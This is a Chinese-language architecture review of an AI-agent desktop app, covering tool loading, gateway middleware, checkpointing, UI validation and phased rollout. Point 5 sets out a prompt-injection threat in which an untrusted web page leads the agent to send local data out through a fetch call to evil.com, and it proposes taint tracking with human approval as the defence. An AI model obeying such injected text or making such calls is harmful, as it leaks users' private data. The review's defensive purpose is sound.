**这份 v2.0 重构设计已经达到可以直接进评审并落地的工业级水准**，相比 v1 草案做的几次“减法与纠偏”都非常老道：保留已验证的 7,013 行 Go 采集器（`cbr-net`）、维持 `cbr-core` 独立进程以防 C++ DuckDB/ONNX Runtime 崩溃拖垮主业务进程、弃用黑盒 `deepagents` 转而统一到仓库已有的 `ai@^7` + 纯 `StateGraph`、用 `max_source_as_of <= as_of` 锁死双模式 PIT 防未来泄漏、用 `ref("ev_xxx")` 在动态 UI 协议层封死 LLM 产数值，以及半透膜 Brainstorm 模型，全都切在了真实痛点上。

核对完你引用的最新生态接口（Vercel AI SDK v7 的 `ToolLoopAgent` / `toolSearch` / `pruneMessages` / `Experimental_DecisionModelV4`、`@openuidev/react-lang` 1.x 与 `@ax-llm/ax` 的 `AxGEPA`）后，这套方案技术可行性很高，但在 **Phase 0 正式敲代码前，文档里还藏着 6 个不修就会在联调期爆雷的架构细节**。

---

## Phase 0 开工前必须堵上的 6 个架构暗坑

**1. `toolSearch` 与 `compute(tool, params)` 存在机制打架（第 7.2 节）**
文档计划常驻 8 个动词（其中包含泛化包装动词 `compute(tool, params)`），同时又想用 `ai@7` 的 `toolSearch` 按需加载 9 个确定性计算工具的完整参数 Schema。但 `ai@7` 的 `toolSearch()` 实际生命周期是：搜索匹配的 **deferred tools** 并将其加入下一轮的直接工具定义队列（受 `activeTools` 约束，且新发现的工具只能在**下一个 model step** 调用，不能和 `toolSearch` 同轮并行调用）。如果保留泛化的 `compute(tool, params)`，模型无法对具体计算工具的 `params` 享受原生 JSON Schema 校验与受限解码；如果让 `toolSearch` 直接激活这 9 个工具为一级工具调用，`compute` 就多余了。

* **建议修订**：砍掉泛化的 `compute` 包装层，改为 **「7 个常驻核心动词 + `toolSearch` + 按需激活的领域计算工具」**；`as_of` / `pit_strict` / 权限注入统一收口在每个领域工具的 `execute` 包装器与 `prepareStep` 的 `activeTools` 中，既省常驻 Token，又保住强类型参数约束。

**2. 内网网关 DSML 中间件的“第二轮回传”与流式前缀泄漏（第 6.1 节 & Phase 0）**
在 `wrapLanguageModel` 里挂轻量 DSML 解析中间件规整 `<｜DSML｜...>` 是务实方案，但 Phase 0 冒烟必须测透三个真实暗坑：

* **流式边界缓冲**：流式 chunk 经常把标签劈成 `<｜DS` 和 `ML｜invoke...>`，中间件必须维护一个前缀状态机缓冲区，遇到疑似标签前缀先暂存再放行，否则前端打字机流里会闪现残缺标签。
* **第二轮 `role: "tool"` 回传兼容性**：很多漏解析 DSML 的内网兼容网关，不仅第一轮吐原始文本，在第二轮你把 `tool_call_id` + `role: "tool"` 塞回给它时，会直接报 400 或忽略工具结果。**Phase 0 验收必须把“Turn 1 触发工具 → Turn 2 回传结果继续推理”的完整闭环写死为必过用例**。
* **`pruneMessages` 别误伤推理链**：使用 `ai@7` 的 `pruneMessages` 裁剪上下文时，注意保留最后一条消息的推理段并警惕 `emptyMessages: 'remove'` 删掉带位置配置更新的空系统消息，避免破坏推理模型的缓存命中或触发历史消息校验报错。

**3. JEV 接管 9 个控制点：`Experimental` API 隔离、延迟叠加与安全降级红线（第 8 节）**
AI SDK v7 中 `DecisionModelV4` 目前仍是带前缀的实验性接口（`@ai-sdk/provider` 中的 `Experimental_DecisionModelV4` 与 `experimental_decide`），直接耦合进业务编排层会有小版本破坏性变更风险。同时，让 JEV 接管多达 9 个控制流节点，会带来两个隐性问题：

* **串行延迟放大**：如果单步循环里连续串行调用 JEV 做相关性打分、停止判定、HITL 判定和 UI 模板路由，交互体感会明显发沉。建议只对**真正非确定性的语义分支**走 JEV，确定性规则（如字数/步数阈值、硬权限级别）留在本地代码判断。
* **HITL 门禁只能单向升级**：明确写死一条护栏——**`L1`/`L2` 高风险动作由权限表静态强制触发 `ask_human`，JEV 永远只能把模糊的 `L0` 升级为人工审批，绝不能反向把高危动作降级放行**；同时在外层包一层自己的 `DecisionPort` 适配器，隔离 `Experimental_DecisionModelV4` 的签名变动。

**4. 自研 JSONL `BaseCheckpointSaver` 的并发与崩溃恢复细节（第 6.1 节）**
放弃 `better-sqlite3` 避开 Electron C++ ABI 重建坑非常明智，但论文轨道有 **R0 三主体并行取证**，且 `utilityProcess` 内同时跑多会话、Monitor 与多蜂群，纯 JSONL Checkpointer 必须在 Phase 1 写死四条实现约定：

* **按 `thread_id` 物理分片**（`checkpoints/<thread_id>.jsonl`），严禁全局单文件追加；
* **同线程串行写锁（in-process mutex）**，防止并行分支同时 append 导致行交错；
* **崩溃半行自愈**：Electron 被强杀（SIGKILL）时 JSONL 末尾可能留下半行残缺 JSON，读取恢复时需校验每行完整度并安全截断损毁尾行；
* **只存指针与摘要**：绝不把完整网页快照或大表塞进 LangGraph State，只存 `ev://` / `ws://` 句柄，否则长会话重启加载 JSONL 会明显卡顿。

**5. 安全域 B（`persist:osint`）的数据外泄信道与反爬反噬（第 4 & 12.3 节）**
隔离分区零 preload 防住了“网页打穿客户端”，但还没完全封死**间接提示词注入导致的数据外泄**与**浏览器资源/指纹坑**：

* **污点传播（Taint Tracking）防外泄**：当某次 Agent 运行读取过 `untrusted: true` 的 `web://snap/...` 后，页面里的恶意指令可能诱导 Agent 把当前会话的本地风控数据拼进 URL 查询参数，再调 `fetch("[https://evil.com/?d=](https://evil.com/?d=)...")` 偷传出去。建议在 ACI 门卫里加上**污点升级规则**：只要当前上下文已污染（读过外部不可信内容），后续向非白名单域名发起 `fetch` 或提交 `propose`，自动升级为 `ask_human` 确认。
* **封死跨协议导航与 Tab 上限**：在 `persist:osint` 的 `will-navigate` 和 `setWindowOpenHandler` 中显式拦截 `cbr-app://`、`file://` 及一切自定义系统协议，并给无头 `WebContents` 设硬池上限（如最多 2–3 个并发实例 + 超时强销毁），防内存雪崩。
* **`need_login` 窗口期间断开 CDP**：金融站点对 `webContents.debugger`（CDP）的检测极其敏感，弹出人工登录窗时建议临时 detach CDP，仅保留轻量的 `webRequest` 监听，避免触发目标站点风控锁号。

**6. OpenUI 1.x 流式渲染下 `ref("ev_xxx")` 的中间态抖动（第 10.1 节）**
`@openuidev/react-lang` 1.x 是按流式 Token 增量解析渲染的。如果校验器在流式未闭合阶段看到半截字符串 `ref("ev_01` 就立刻判违规并降级成灰色「未核验文本」，用户在看流式回复时会看到指标卡片反复闪烁报错。

* **建议做法**：校验器区分 `streaming_pending`（以 `ref(` 开头且尚未闭合，渲染骨架态）与 `literal_violation`（明确出现了字面数字，立刻拦截/降级）；同时让 `cbr-core` 的确定性工具提前算好常用派生展示字段（如 `delta_pct`、`formatted_value`），免得 LLM 为了填 `MetricCard.delta` 忍不住自己心算减法。

---

## 落地节奏微调：建议把 Phase 1 拆成 1A / 1B

当前文档里的 **Phase 1 同时并发改动了四条高耦合主干**（Electron 进程迁出 + ACI/双轨编排与 Rust 并发池 + OpenUI/A2UI 与全 7 空间 Copilot + 前端全量会话态隔离），联调期一旦出 Bug 极难定位问题出在 `MessagePort`、DSML 解析、前端 Store 还是 OpenUI 校验器。建议在不拉长总工期的前提下，将 Phase 1 切出两个清晰检查点：

| 切分阶段 | 聚焦范围 | 独立验收信号 |
| --- | --- | --- |
| **Phase 1A（运行时与数据主干）** | `utilityProcess` + `MessagePort` 迁出、前端会话态按 `session_id` 隔离、ACI 7 动词 + `toolSearch` + JSONL Checkpointer、`cbr-core` 只读并发池、`knowledge.recall` | 两会话切换零串台；通过纯文本/简单 JSON 调试台稳定跑通全部 ACI 工具、PIT 注入与断点续跑 |
| **Phase 1B（AI-Native 表现层）** | OpenUI × A2UI 12 组件融合 + `ref()` 流式校验、全 7 空间 `useViewContext`（含 lint 门禁）、与 `Cmd+K` 统一的命令表 | 字面数字拦截与流式渲染零抖动；全空间 Copilot 可读选区并触发 `L0` 导航与 `L1` 审批卡 |
